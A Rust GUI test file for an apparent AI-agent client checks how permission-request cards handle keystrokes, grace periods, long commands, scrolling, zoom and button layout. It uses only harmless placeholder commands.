use super::cards::pause;
use super::*;

#[gpui::test]
fn request_keys_are_ignored_while_typing(cx: &mut TestAppContext) {
    let (wb, cx) = open_live(cx);
    cx.simulate_keystrokes("enter");
    incoming(&wb, cx, request("r1", 1));
    cx.executor()
        .advance_clock(std::time::Duration::from_millis(
            crate::state::MODAL_GRACE_MS + 50,
        ));
    cx.simulate_input("y");
    let input = wb.read_with(cx, |t, _| t.input.clone());
    assert_eq!(input.read_with(cx, |i, _| i.text().to_string()), "y");
    assert!(
        responses(&sent(&wb, cx)).is_empty(),
        "y was text, not an answer"
    );
    cx.simulate_keystrokes("escape y");
    assert_eq!(
        responses(&sent(&wb, cx)),
        vec![("r1".to_string(), Decision::Allow)]
    );
    resolved(&wb, cx, "r1", true);
    wb.read_with(cx, |t, _| {
        let l = t.live_ref().unwrap();
        assert!(l.model.permissions.is_empty());
        assert_eq!(l.model.mode, Mode::Normal);
    });
}

#[gpui::test]
fn request_keys_wait_for_the_grace_period(cx: &mut TestAppContext) {
    use std::time::{Duration, Instant};
    let (wb, cx) = open_live(cx);
    sent(&wb, cx);
    let set_clock = |wb: &Entity<Workbench>, cx: &mut VisualTestContext, at: Instant| {
        wb.update(cx, |t, _| t.live_mut().unwrap().started = at);
    };
    set_clock(&wb, cx, motion::now() + Duration::from_secs(3600));
    incoming(&wb, cx, request("r1", 1));
    cx.simulate_keystrokes("y");
    assert!(
        responses(&sent(&wb, cx)).is_empty(),
        "too soon after it appeared"
    );
    set_clock(&wb, cx, motion::now() - Duration::from_secs(10));
    cx.simulate_keystrokes("y");
    assert_eq!(
        responses(&sent(&wb, cx)),
        vec![("r1".to_string(), Decision::Allow)]
    );
}

#[gpui::test]
fn a_card_that_just_came_does_not_hold_the_keys_sheet_open(cx: &mut TestAppContext) {
    let (wb, cx) = open_live(cx);
    let later = motion::now() + std::time::Duration::from_secs(3600);
    wb.update(cx, |t, _| t.live_mut().unwrap().started = later);
    cx.simulate_keystrokes("?");
    let open =
        |cx: &mut VisualTestContext| wb.read_with(cx, |t, _| t.live_ref().unwrap().model.help);
    assert!(open(cx));
    incoming(&wb, cx, request("r1", 1));
    cx.simulate_keystrokes("escape");
    assert!(!open(cx));
    cx.simulate_keystrokes("y");
    assert!(responses(&sent(&wb, cx)).is_empty(), "the card still waits");
}

#[gpui::test]
fn what_is_typed_after_a_send_is_text_and_answers_no_card(cx: &mut TestAppContext) {
    let (wb, cx) = open_live(cx);
    let input = wb.read_with(cx, |t, _| t.input.clone());
    cx.simulate_keystrokes("enter");
    cx.simulate_input("go");
    cx.simulate_keystrokes("enter");
    let calls = sent(&wb, cx);
    assert!(
        matches!(&calls[..], [Call::TurnSend { node_id: 2, .. }]),
        "{calls:?}"
    );
    assert!(cx.update(|w, cx| input.read(cx).focus.is_focused(w)));
    let mut reply = node(4, Some(3), Role::Assistant);
    reply.status = clerse_protocol::NodeStatus::Streaming;
    let started = json!(clerse_protocol::TurnStarted {
        user_node: node(3, Some(2), Role::User),
        assistant_node: reply,
    });
    wb.update_in(cx, |t, w, cx| {
        t.with_live(w, cx, |l| {
            l.model.on_response(&calls[0], Ok(started));
        });
    });
    cx.run_until_parked();
    let selected = wb.read_with(cx, |t, _| t.live_ref().unwrap().model.selected);
    assert_eq!(selected, Some(4));
    incoming(&wb, cx, request("r1", 1));
    set_guard_clock(&wb, cx, 10);
    cx.simulate_input("yes and any day");
    assert_eq!(
        input.read_with(cx, |i, _| i.text().to_string()),
        "yes and any day"
    );
    assert!(responses(&sent(&wb, cx)).is_empty(), "text, not an answer");
}

#[gpui::test]
fn a_text_typed_over_a_new_card_never_answers_it(cx: &mut TestAppContext) {
    use std::time::Duration;
    let (wb, cx) = open_live(cx);
    sent(&wb, cx);
    set_guard_clock(&wb, cx, -3600);
    incoming(&wb, cx, request("r1", 1));
    let start = motion::now();
    for i in 0..34 {
        wb.update(cx, |t, _| {
            t.live_mut().unwrap().started = start - Duration::from_millis(i * 90);
        });
        cx.simulate_keystrokes(["o", "y", "a", "n", "d"][i as usize % 5]);
    }
    assert!(responses(&sent(&wb, cx)).is_empty(), "still typing");
    wb.update(cx, |t, _| {
        t.live_mut().unwrap().started = start - Duration::from_secs(5);
    });
    cx.simulate_keystrokes("y");
    assert_eq!(
        responses(&sent(&wb, cx)),
        vec![("r1".to_string(), Decision::Allow)]
    );
}

#[gpui::test]
fn enter_reaches_the_text_box_during_the_grace_period(cx: &mut TestAppContext) {
    let (wb, cx) = open_live(cx);
    sent(&wb, cx);
    set_guard_clock(&wb, cx, -3600);
    incoming(&wb, cx, request("r1", 1));
    cx.simulate_keystrokes("enter");
    set_guard_clock(&wb, cx, 10);
    cx.simulate_input("okay why");
    let input = wb.read_with(cx, |t, _| t.input.clone());
    assert_eq!(input.read_with(cx, |i, _| i.text().to_string()), "okay why");
    assert!(responses(&sent(&wb, cx)).is_empty());
}

pub(super) fn click_decision_of(
    wb: &Entity<Workbench>,
    cx: &mut VisualTestContext,
    id: &str,
    key: &str,
) {
    let sel = decision_of(wb, cx, id, key);
    click_on(cx, sel);
}

pub(super) fn decision_of(
    wb: &Entity<Workbench>,
    cx: &mut VisualTestContext,
    id: &str,
    key: &str,
) -> &'static str {
    draw(cx);
    let (win, item) = wb.read_with(cx, |t, _| {
        let l = t.live_ref().unwrap();
        let at = l.request_of_item.iter().find(|(_, r)| r.as_str() == id);
        *at.expect("the request has a card on the canvas").0
    });
    Box::leak(format!("decide-{win}-{item}-{key}").into_boxed_str())
}

pub(super) fn active(wb: &Entity<Workbench>, cx: &mut VisualTestContext) -> Vec<String> {
    use crate::canvas::scene::{Body, Item};
    draw(cx);
    wb.read_with(cx, |t, _| {
        let l = t.live_ref().unwrap();
        let cards = t.scene.windows.iter().flat_map(|w| match &w.body {
            Body::Thread { items, .. } => (items.iter().enumerate())
                .filter(|(_, i)| matches!(i, Item::Permission(p) if p.active))
                .map(|(i, _)| l.request_of_item[&(w.id, i)].clone())
                .collect(),
            _ => vec![],
        });
        cards.collect()
    })
}

#[gpui::test]
fn a_click_on_the_rows_left_out_shows_them(cx: &mut TestAppContext) {
    use crate::canvas::scene::{Body, Item};
    let (wb, cx) = open_live(cx);
    sent(&wb, cx);
    let mut ask = permission("r1", 1);
    ask.tool_name = "Write".into();
    ask.kind = crate::fixtures::kind_of("Write");
    let lines: Vec<_> = (0..12).map(|i| i.to_string()).collect();
    ask.input = serde_json::json!({ "file_path": "/x", "content": lines.join("\n") });
    let arrives = |ask: &PermissionRequest| {
        Incoming::msg(ServerMsg::event(Event::ControlRequest(ask.clone())))
    };
    incoming(&wb, cx, arrives(&ask));
    let open = |cx: &mut VisualTestContext| {
        cx.run_until_parked();
        wb.read_with(cx, |t, _| {
            let of = |b: &Body| match b {
                Body::Thread { items, .. } => items.iter().find_map(|i| match i {
                    Item::Permission(p) => Some((p.files[0].rows.len(), p.open)),
                    _ => None,
                }),
                _ => None,
            };
            t.scene
                .windows
                .iter()
                .find_map(|w| of(&w.body))
                .expect("a card")
        })
    };
    assert_eq!(open(cx), (12, false));
    let more = decision_of(&wb, cx, "r1", "y").replace("decide-", "ask-more-");
    let more = more.replace("-y", "-0");
    click_on(cx, Box::leak(more.into_boxed_str()));
    assert_eq!(open(cx), (12, true));
    let mut other = ask;
    other.request_id = "r2".into();
    incoming(&wb, cx, arrives(&other));
    assert_eq!(open(cx), (12, true));
    assert!(responses(&sent(&wb, cx)).is_empty(), "no answer");
}

#[gpui::test]
fn a_tall_card_opens_at_what_it_asks(cx: &mut TestAppContext) {
    let (wb, cx) = open_live(cx);
    let mut ask = permission("r1", 1);
    ask.details = (0..60).map(|i| format!("line {i}")).collect();
    let arrives = |ask: &PermissionRequest| {
        Incoming::msg(ServerMsg::event(Event::ControlRequest(ask.clone())))
    };
    let view = |cx: &mut VisualTestContext| {
        draw(cx);
        wb.read_with(cx, |t, cx| t.windows[&1].read(cx).scroll.bounds())
    };
    let opened = |cx: &mut VisualTestContext| {
        let (view, card) = (view(cx), cx.debug_bounds("perm-card").expect("the card"));
        assert!(card.size.height > view.size.height, "{card:?} in {view:?}");
        let down = card.top() - view.top();
        assert!(down >= px(14.) && down < px(60.), "{card:?} in {view:?}");
    };
    incoming(&wb, cx, arrives(&ask));
    opened(cx);
    opened(cx);
    let yes = decision_of(&wb, cx, "r1", "y");
    let at = view(cx).center();
    let wheel = |cx: &mut VisualTestContext| {
        cx.simulate_event(gpui::ScrollEvent {
            position: at,
            delta: gpui::ScrollDelta::Pixels(point(px(0.), px(-9000.))),
            ..Default::default()
        });
    };
    wheel(cx);
    for _ in 0..2 {
        let (view, yes) = (view(cx), cx.debug_bounds(yes).expect("the button"));
        assert!(yes.bottom() < view.bottom(), "{yes:?} in {view:?}");
    }
    let mut other = ask;
    other.request_id = "r2".into();
    incoming(&wb, cx, arrives(&other));
    let first = wb.read_with(cx, |t, cx| t.windows[&1].read(cx).first_card());
    assert!(first.is_some());
}

fn run_lines(id: &str, driver: clerse_protocol::Driver, lines: usize) -> Incoming {
    let mut ask = permission(id, 1);
    let command: Vec<_> = (1..=lines).map(|n| format!("line {n}")).collect();
    ask.driver = driver;
    ask.input = json!({ "command": command.join("\n") });
    Incoming::msg(ServerMsg::event(Event::ControlRequest(ask)))
}

fn drawn(cx: &mut VisualTestContext, sel: &'static str) -> gpui::Bounds<Pixels> {
    draw(cx);
    cx.debug_bounds(sel)
        .unwrap_or_else(|| panic!("{sel} is drawn"))
}

fn list_of(wb: &Entity<Workbench>, cx: &mut VisualTestContext) -> gpui::Bounds<Pixels> {
    draw(cx);
    wb.read_with(cx, |t, cx| t.windows[&1].read(cx).scroll.bounds())
}

fn above_the_message_box(wb: &Entity<Workbench>, cx: &mut VisualTestContext, all: &[&'static str]) {
    let zoom = wb.read_with(cx, |t, _| t.camera.zoom);
    let end = list_of(wb, cx).bottom() - px(clerse_theme::tokens::COMPOSER_TAB_H * zoom);
    for sel in all {
        let there = cx.debug_bounds(sel).unwrap_or_else(|| panic!("{sel}"));
        assert!(there.bottom() <= end, "{sel}: {there:?} ends below {end:?}");
    }
}

fn answers_show(wb: &Entity<Workbench>, cx: &mut VisualTestContext, id: &str) {
    let buttons = ["y", "a", "n", "d", "r"].map(|key| decision_of(wb, cx, id, key));
    above_the_message_box(wb, cx, &buttons);
}

fn first_line_shows(wb: &Entity<Workbench>, cx: &mut VisualTestContext) {
    let (list, frame) = (list_of(wb, cx), drawn(cx, "perm-box"));
    assert!(frame.top() >= list.top(), "{frame:?} in {list:?}");
    assert_eq!(drawn(cx, "perm-command").top(), frame.top());
}

fn size_chat(wb: &Entity<Workbench>, cx: &mut VisualTestContext, (w, h): (f32, f32)) {
    wb.update(cx, |t, cx| {
        let chat = t.scene.windows.iter_mut().find(|w| w.id == 1).unwrap();
        (chat.rect.w, chat.rect.h) = (w, h);
        t.sync(cx);
    });
    draw(cx);
}

#[gpui::test]
fn a_long_command_leaves_its_buttons_in_sight(cx: &mut TestAppContext) {
    use clerse_protocol::Driver::{Claude, Codex};
    for driver in [Claude, Codex] {
        for (w, h) in [(896., 561.), (1600., 1000.)] {
            let (wb, cx) = open_live(cx);
            cx.simulate_resize(gpui::size(px(w), px(h)));
            incoming(&wb, cx, run_lines("r1", driver, 40));
            for chat in [(860., 900.), (390., 900.), (390., 600.), (860., 600.)] {
                size_chat(&wb, cx, chat);
                answers_show(&wb, cx, "r1");
                first_line_shows(&wb, cx);
            }
        }
    }
}

#[gpui::test]
fn a_long_first_message_is_cut_to_whole_lines_and_leaves_its_facts_in_sight(
    cx: &mut TestAppContext,
) {
    use clerse_protocol::{ChatOpening, OpeningKind, OpeningOutcome};
    use clerse_theme::tokens::*;
    let (wb, cx) = open_live(cx);
    cx.simulate_resize(gpui::size(px(1600.), px(1000.)));
    let mut ask = permission("r1", 1);
    let lines: Vec<_> = (1..=60).map(|n| format!("line {n}")).collect();
    ask.opens = Some(ChatOpening {
        kind: OpeningKind::New,
        text: lines.join("\n"),
        outcome: OpeningOutcome::Starts {
            folder: Some("/tmp/shop".into()),
            repos: vec!["/tmp/designs".into()],
            account: "Claude".into(),
        },
    });
    incoming(
        &wb,
        cx,
        Incoming::msg(ServerMsg::event(Event::ControlRequest(ask))),
    );
    for chat in [(860., 900.), (390., 900.)] {
        size_chat(&wb, cx, chat);
        answers_show(&wb, cx, "r1");
        first_line_shows(&wb, cx);
        above_the_message_box(&wb, cx, &["perm-opening-1", "perm-opening-says"]);
        let zoom = wb.read_with(cx, |t, _| t.camera.zoom);
        let frame = f32::from(drawn(cx, "perm-box").size.height) / zoom;
        let rows = (frame - PERM_MORE_H - PERM_CODE_PAD_Y) / PERM_COMMAND_LINE;
        assert!((rows - rows.round()).abs() < 0.1, "{rows} rows in {chat:?}");
        let shown = rows.round() as usize;
        assert!(shown >= 3, "{shown} rows in {chat:?}");
        let more = format!("\u{2026} {} more lines", 60 - shown);
        drawn(cx, Box::leak(more.into_boxed_str()));
    }
}

fn wheel(cx: &mut VisualTestContext, at: Point<Pixels>, y: f32) {
    cx.simulate_event(gpui::ScrollEvent {
        position: at,
        delta: ScrollDelta::Pixels(point(px(0.), px(y))),
        ..Default::default()
    });
    draw(cx);
}

#[gpui::test]
fn the_wheel_leaves_a_long_command_at_its_end(cx: &mut TestAppContext) {
    for (w, h) in [(896., 561.), (1600., 1000.)] {
        let (wb, cx) = open_live(cx);
        cx.simulate_resize(gpui::size(px(w), px(h)));
        incoming(
            &wb,
            cx,
            run_lines("r1", clerse_protocol::Driver::Claude, 40),
        );
        let chat = |cx: &mut VisualTestContext| super::scroll::chat_offset(&wb, 1, cx);
        let (at, stood) = (list_of(&wb, cx).center(), chat(cx));
        wheel(cx, at, -20.);
        assert_eq!(chat(cx), stood, "the command moves, not the chat");
        let (frame, text) = (drawn(cx, "perm-box"), drawn(cx, "perm-command"));
        assert_eq!(text.top(), frame.top() - px(20.));
        wheel(cx, at, -9000.);
        assert_eq!(chat(cx), stood);
        let (frame, text) = (drawn(cx, "perm-box"), drawn(cx, "perm-command"));
        assert!(
            text.bottom() < frame.bottom(),
            "line 40: {text:?} {frame:?}"
        );
        let end = frame.top() - text.top();
        wheel(cx, at, -20.);
        let moved = chat(cx);
        assert!(moved < stood, "its end: the chat goes on");
        wheel(cx, at, 20.);
        assert_eq!(chat(cx), moved, "the command goes back first");
        let (frame, text) = (drawn(cx, "perm-box"), drawn(cx, "perm-command"));
        assert_eq!(frame.top() - text.top(), end - px(20.));
        wheel(cx, at, 9000.);
        let read = chat(cx);
        wheel(cx, at, 10.);
        assert!(chat(cx) > read, "its beginning: the chat goes back");
    }
}

#[gpui::test]
fn a_long_command_stays_where_it_was_for_a_reply(cx: &mut TestAppContext) {
    let claude = clerse_protocol::Driver::Claude;
    let (wb, cx) = open_live(cx);
    cx.simulate_resize(gpui::size(px(1600.), px(1000.)));
    incoming(&wb, cx, run_lines("r1", claude, 40));
    answers_show(&wb, cx, "r1");
    let at = list_of(&wb, cx).center();
    wheel(cx, at, -100.);
    let place = |cx: &mut VisualTestContext| {
        let (frame, text) = (drawn(cx, "perm-box"), drawn(cx, "perm-command"));
        (frame.top() - text.top(), frame.size.height)
    };
    let (read, tall) = place(cx);
    assert_eq!(read, px(100.));

    super::clear::later(cx, 2000);
    cx.simulate_keystrokes("r");
    above_the_message_box(&wb, cx, &["perm-reply-box"]);
    let (kept, lower) = place(cx);
    assert_eq!(kept, read, "the reply box leaves it there");
    assert!(lower < tall, "{lower:?} makes room in {tall:?}");
    cx.simulate_keystrokes("escape");
    let (kept, again) = place(cx);
    assert_eq!(kept, read);
    assert!((again - tall).abs() < px(1.), "{again:?}, not {tall:?}");

    let mut reply = node(2, Some(1), Role::Assistant);
    let done = |id: &str| clerse_protocol::ToolCall {
        id: id.into(),
        name: "Read".into(),
        kind: crate::fixtures::kind_of("Read"),
        input: json!({ "file_path": "/w/a" }),
        result: Some(String::new()),
        ..Default::default()
    };
    reply.content.tools = vec![done("t1"), done("t2")];
    let event = ServerMsg::event(Event::NodeUpdated { node: reply });
    incoming(&wb, cx, Incoming::msg(event));
    super::clear::later(cx, 2000);
    assert_eq!(place(cx).0, read, "rows above it leave it there");

    resolved(&wb, cx, "r1", true);
    super::clear::later(cx, 2000);
    incoming(&wb, cx, run_lines("r2", claude, 40));
    first_line_shows(&wb, cx);
}

pub(super) fn zoomed(wb: &Entity<Workbench>, cx: &mut VisualTestContext, zoom: f32) {
    wb.update(cx, |t, cx| {
        t.camera.zoom = zoom;
        t.sync(cx);
        cx.notify();
    });
    draw(cx);
}

#[gpui::test]
fn a_short_command_has_no_box(cx: &mut TestAppContext) {
    let line = clerse_theme::tokens::TYPE_PERM_CODE * clerse_theme::tokens::PERM_LINE;
    let (mut titles, mut ends) = (vec![], vec![]);
    for lines in [1, 3] {
        let (wb, cx) = open_live(cx);
        cx.simulate_resize(gpui::size(px(1600.), px(1000.)));
        let mut ask = permission("r1", 1);
        ask.input = json!({ "command": format!("echo '{}'", vec!["a"; lines].join("\n")) });
        incoming(
            &wb,
            cx,
            Incoming::msg(ServerMsg::event(Event::ControlRequest(ask))),
        );
        zoomed(&wb, cx, 1.);
        let button = decision_of(&wb, cx, "r1", "y");
        let top = list_of(&wb, cx).top();
        titles.push(drawn(cx, "perm-words").top() - top);
        ends.push(drawn(cx, button).top() - top);
        assert!(cx.debug_bounds("perm-box").is_none());
        for low in [(860., 260.), (390., 260.)] {
            size_chat(&wb, cx, low);
            assert!(cx.debug_bounds("perm-box").is_none(), "{lines} in {low:?}");
        }
    }
    assert_eq!(
        titles[0], titles[1],
        "the title stays beside the first line"
    );
    let more = f32::from(ends[1] - ends[0]);
    assert!((more - 2. * line).abs() < 0.6, "{more} for two lines");
}

#[gpui::test]
fn the_foot_of_a_long_command_counts_what_is_hidden(cx: &mut TestAppContext) {
    use clerse_theme::{motion, tokens::*};
    let (wb, cx) = open_live(cx);
    cx.simulate_resize(gpui::size(px(1600.), px(1000.)));
    let claude = clerse_protocol::Driver::Claude;
    incoming(&wb, cx, run_lines("r1", claude, 90));
    zoomed(&wb, cx, 1.);
    let line = TYPE_PERM_CODE * PERM_LINE;
    let text = f32::from(drawn(cx, "perm-box").size.height) - PERM_MORE_H - PERM_CODE_PAD_Y;
    let shown = (text / line).round() as usize;
    let foot = |words: String| -> &'static str { Box::leak(words.into_boxed_str()) };
    let below = |n: usize| foot(format!("\u{2026} {n} more lines"));
    let at_the_end = foot(format!("\u{2026} {} lines above", 90 - shown));
    let last = foot("\u{2026} 1 more line".into());
    let at = drawn(cx, below(90 - shown)).center();

    let start = motion::now_ms();
    motion::hold_clock(start);
    click(cx, at);
    motion::hold_clock(start + 1000.);
    let page = shown - 1;
    drawn(cx, below(90 - shown - page));
    drawn(cx, below(90 - shown - page));
    let moved = drawn(cx, "perm-box").top() - drawn(cx, "perm-command").top();
    let moved = f32::from(moved) / line;
    assert!((moved - page as f32).abs() < 0.1, "{moved} lines of {page}");

    wheel(cx, at, -9000.);
    drawn(cx, at_the_end);
    wheel(cx, at, line);
    drawn(cx, last);
    wheel(cx, at, -9000.);
    drawn(cx, at_the_end);
    click(cx, at);
    motion::hold_clock(start + 2000.);
    draw(cx);
    drawn(cx, below(90 - shown));
    first_line_shows(&wb, cx);
}

#[gpui::test]
fn a_long_command_keeps_its_line_when_the_canvas_zooms(cx: &mut TestAppContext) {
    let (wb, cx) = open_live(cx);
    cx.simulate_resize(gpui::size(px(1600.), px(1000.)));
    let claude = clerse_protocol::Driver::Claude;
    incoming(&wb, cx, run_lines("r1", claude, 40));
    let at = list_of(&wb, cx).center();
    let zoom = |cx: &mut VisualTestContext, zoom: f32| {
        zoomed(&wb, cx, zoom);
        let (frame, text) = (drawn(cx, "perm-box"), drawn(cx, "perm-command"));
        let of = |h: Pixels| f32::from(h) / zoom;
        (of(frame.top() - text.top()), of(frame.size.height))
    };
    zoom(cx, 1.);
    wheel(cx, at, -100.);
    for by in [1., 0.6, 1.3, 1.] {
        let (read, tall) = zoom(cx, by);
        let (_, first) = zoom(cx, 1.);
        assert!((read - 100.).abs() < 1.5, "{read} at {by}");
        assert!((tall - first).abs() < 1.5, "{tall}, not {first}, at {by}");
        zoom(cx, by);
        answers_show(&wb, cx, "r1");
    }
}

#[gpui::test]
fn a_thin_bar_shows_how_far_a_long_command_is_read(cx: &mut TestAppContext) {
    use clerse_theme::tokens::{PERM_MORE_H, PERM_THUMB_INSET};
    let (wb, cx) = open_live(cx);
    cx.simulate_resize(gpui::size(px(1600.), px(1000.)));
    let claude = clerse_protocol::Driver::Claude;
    incoming(&wb, cx, run_lines("r1", claude, 40));
    let at = list_of(&wb, cx).center();
    assert!(cx.debug_bounds("list-thumb").is_none());
    for zoom in [1., 0.6] {
        zoomed(&wb, cx, zoom);
        wheel(cx, at, -9000.);
        let (frame, bar) = (drawn(cx, "perm-box"), drawn(cx, "list-thumb"));
        let below = f32::from(frame.bottom() - bar.bottom()) / zoom;
        let foot = PERM_MORE_H + PERM_THUMB_INSET;
        assert!((below - foot).abs() < 2., "{below}, not {foot}, at {zoom}");
        wheel(cx, at, 9000.);
        let above = f32::from(drawn(cx, "list-thumb").top() - frame.top()) / zoom;
        assert!((above - PERM_THUMB_INSET).abs() < 2., "{above} at {zoom}");
    }
}

#[gpui::test]
fn a_command_scrolled_out_of_sight_keeps_its_height(cx: &mut TestAppContext) {
    for (lines, boxed) in [(1, false), (40, true)] {
        let (wb, cx) = open_live(cx);
        cx.simulate_resize(gpui::size(px(1600.), px(1000.)));
        let command: Vec<_> = (1..=lines).map(|n| format!("line {n}")).collect();
        let mut ask = permission("r1", 1);
        ask.input = json!({ "command": command.join("\n") });
        ask.details = (0..120).map(|i| format!("detail {i}")).collect();
        let event = ServerMsg::event(Event::ControlRequest(ask));
        incoming(&wb, cx, Incoming::msg(event));
        let tall = drawn(cx, "perm-card").size.height;
        let at = list_of(&wb, cx).center();
        for _ in 0..3 {
            wheel(cx, at, -9000.);
        }
        let card = drawn(cx, "perm-card");
        assert!(card.top() < px(-500.), "above the window: {card:?}");
        assert!((card.size.height - tall).abs() < px(1.), "{lines} lines");
        assert_eq!(cx.debug_bounds("perm-box").is_some(), boxed);
        let foot = cx.debug_bounds("\u{2026} 37 more lines");
        assert_eq!(foot.is_some(), boxed, "it counts as before");
    }
}

#[gpui::test]
fn a_key_brings_a_cut_off_card_back_whole_and_the_next_one_answers(cx: &mut TestAppContext) {
    let long = vec!["one line"; 40].join("\n");
    for (command, text_rows) in [(&long[..], 0), ("ls", 7), ("ls", 8)] {
        for scrolled_to_the_end in [true, false] {
            let what = format!("{text_rows} rows, at the end: {scrolled_to_the_end}");
            let (wb, cx) = open_live(cx);
            cx.simulate_resize(gpui::size(px(896.), px(561.)));
            let mut ask = permission("r1", 1);
            ask.input = json!({ "command": command });
            ask.details = (0..text_rows).map(|i| format!("detail {i}")).collect();
            let event = ServerMsg::event(Event::ControlRequest(ask));
            incoming(&wb, cx, Incoming::msg(event));
            click_on(cx, "win-max-frame-1");
            pause(&wb, cx);
            let (list, came) = (list_of(&wb, cx), drawn(cx, "perm-card"));
            let beside_the_card = point(list.left() + px(4.), list.center().y);
            wheel(cx, beside_the_card, -9000.);
            if !scrolled_to_the_end {
                wheel(cx, beside_the_card, 9.);
            }
            pause(&wb, cx);
            assert!(drawn(cx, "perm-card").top() < list.top(), "{what}");
            sent(&wb, cx);
            cx.simulate_keystrokes("y");
            assert_eq!(responses(&sent(&wb, cx)), [], "{what}");
            pause(&wb, cx);
            assert_eq!(drawn(cx, "perm-card"), came, "{what}: as it came");
            answers_show(&wb, cx, "r1");
            cx.simulate_keystrokes("y");
            let answers = responses(&sent(&wb, cx));
            assert_eq!(answers, [("r1".to_string(), Decision::Allow)], "{what}");
        }
    }
}

thread_local! {
    static FRAMES: std::cell::RefCell<Vec<Vec<gpui::Mark>>> = const { std::cell::RefCell::new(vec![]) };
}

#[gpui::test]
fn no_frame_shows_a_request_without_its_buttons(cx: &mut TestAppContext) {
    gpui::on_marks(|marks, _| FRAMES.with_borrow_mut(|all| all.push(marks.to_vec())));
    for (w, h) in [(896., 561.), (1600., 1000.)] {
        for lines in [1, 40] {
            let (wb, cx) = open_live(cx);
            cx.simulate_resize(gpui::size(px(w), px(h)));
            super::advance_chats(cx, 1.);
            let list = list_of(&wb, cx);
            FRAMES.take();
            let claude = clerse_protocol::Driver::Claude;
            incoming(&wb, cx, run_lines("r1", claude, lines));
            draw(cx);
            let frames = FRAMES.take();
            let shown = |marks: &&Vec<gpui::Mark>| marks.iter().any(|m| m.name == "perm-card");
            let shown: Vec<_> = frames.iter().filter(shown).collect();
            let drawn: Vec<_> = (frames.iter())
                .map(|marks| marks.iter().map(|m| &m.name).collect::<Vec<_>>())
                .collect();
            assert!(!shown.is_empty(), "{lines} lines at {w}: {drawn:?}");
            for marks in shown {
                let buttons = marks.iter().filter(|m| m.name.starts_with("decide-"));
                let ends: Vec<_> = buttons.map(|m| m.bounds.bottom()).collect();
                assert_eq!(ends.len(), 5);
                let seen = ends.iter().all(|end| *end <= list.bottom());
                assert!(seen, "{lines} lines at {w}: {ends:?} in {list:?}");
            }
        }
    }
}

#[gpui::test]
fn the_foot_counts_a_wrapped_line_once(cx: &mut TestAppContext) {
    use clerse_theme::tokens::*;
    let (wb, cx) = open_live(cx);
    cx.simulate_resize(gpui::size(px(1600.), px(1000.)));
    let mut ask = permission("r1", 1);
    let command = vec!["word ".repeat(30); 40].join("\n");
    ask.input = json!({ "command": command });
    incoming(
        &wb,
        cx,
        Incoming::msg(ServerMsg::event(Event::ControlRequest(ask))),
    );
    zoomed(&wb, cx, 1.);
    for chat in [(390., 900.), (860., 900.)] {
        size_chat(&wb, cx, chat);
        let line = TYPE_PERM_CODE * PERM_LINE;
        let rows = |h: Pixels, around: f32| ((f32::from(h) - around) / line).round() as usize;
        let text = drawn(cx, "perm-command").size.height;
        let each = rows(text, 2. * PERM_CODE_PAD_Y) / 40;
        assert!(each > 1, "a line of the command wraps");
        let frame = drawn(cx, "perm-box");
        let whole = rows(frame.size.height, PERM_MORE_H + PERM_CODE_PAD_Y) / each;
        let foot = |words: String| -> &'static str { Box::leak(words.into_boxed_str()) };
        drawn(cx, foot(format!("\u{2026} {} more lines", 40 - whole)));
    }
}

#[gpui::test]
fn the_foot_of_a_first_message_counts_the_rows_one_sees(cx: &mut TestAppContext) {
    use clerse_protocol::{ChatOpening, OpeningKind, OpeningOutcome};
    use clerse_theme::tokens::*;
    let paragraph = |letters: usize| {
        let words = (1..).map(|n| format!("word{n} "));
        let words: String = words.take(letters / 8).collect();
        words.trim_end().to_string()
    };
    let several = format!("{}\n\nshort\n{}", paragraph(3000), paragraph(2000));
    for (window, text) in [
        ((1600., 1000.), paragraph(6000)),
        ((896., 561.), paragraph(3000)),
        ((1600., 1000.), several),
    ] {
        let (wb, cx) = open_live(cx);
        cx.simulate_resize(gpui::size(px(window.0), px(window.1)));
        let mut ask = permission("r1", 1);
        ask.opens = Some(ChatOpening {
            kind: OpeningKind::New,
            text,
            outcome: OpeningOutcome::Starts {
                folder: Some("/tmp/shop".into()),
                repos: vec![],
                account: "Claude".into(),
            },
        });
        let event = ServerMsg::event(Event::ControlRequest(ask));
        incoming(&wb, cx, Incoming::msg(event));
        zoomed(&wb, cx, 1.);
        for chat in [(860., 900.), (390., 900.)] {
            size_chat(&wb, cx, chat);
            zoomed(&wb, cx, 1.);
            let rows = |h: Pixels, around: f32| {
                ((f32::from(h) - around) / PERM_COMMAND_LINE).round() as usize
            };
            let all = rows(drawn(cx, "perm-command").size.height, 2. * PERM_CODE_PAD_Y);
            let frame = drawn(cx, "perm-box");
            let shown = rows(frame.size.height, PERM_MORE_H + PERM_CODE_PAD_Y);
            let hidden = all - shown;
            assert!(hidden > 10, "{hidden} rows hidden in {chat:?}");
            let foot = |words: String| -> &'static str { Box::leak(words.into_boxed_str()) };
            drawn(cx, foot(format!("\u{2026} {hidden} more lines")));
            let at = frame.origin + point(px(PERM_COMMAND_LINE), px(PERM_COMMAND_LINE));
            wheel(cx, at, -3. * PERM_COMMAND_LINE);
            drawn(cx, foot(format!("\u{2026} {} more lines", hidden - 3)));
            wheel(cx, at, -90_000.);
            drawn(cx, foot(format!("\u{2026} {hidden} lines above")));
            wheel(cx, at, PERM_COMMAND_LINE);
            drawn(cx, "\u{2026} 1 more line");
            wheel(cx, at, 90_000.);
        }
    }
}

#[gpui::test]
fn a_request_asked_again_opens_at_its_first_line(cx: &mut TestAppContext) {
    let (wb, cx) = open_live(cx);
    cx.simulate_resize(gpui::size(px(1600.), px(1000.)));
    let claude = clerse_protocol::Driver::Claude;
    incoming(&wb, cx, run_lines("r1", claude, 40));
    let at = list_of(&wb, cx).center();
    wheel(cx, at, -100.);
    resolved(&wb, cx, "r1", true);
    draw(cx);
    incoming(&wb, cx, run_lines("r1", claude, 40));
    first_line_shows(&wb, cx);
}

#[gpui::test]
fn the_button_of_an_always_names_all_it_covers(cx: &mut TestAppContext) {
    let (wb, cx) = open_live(cx);
    let long = format!("network access to https://{}.example", "a".repeat(120));
    let mut rows = vec![];
    for tool in ["Bash", &long] {
        let mut ask = permission(tool, 1);
        ask.tool_name = tool.into();
        incoming(
            &wb,
            cx,
            Incoming::msg(ServerMsg::event(Event::ControlRequest(ask))),
        );
        let sel = decision_of(&wb, cx, tool, "a");
        rows.push(cx.debug_bounds(sel).expect("the button"));
        if tool == long {
            let card = cx.debug_bounds("perm-card").expect("the card");
            assert!(rows[1].right() <= card.right(), "{rows:?} in {card:?}");
        }
        resolved(&wb, cx, tool, false);
    }
    assert!(rows[1].size.height > rows[0].size.height, "{rows:?}");
}

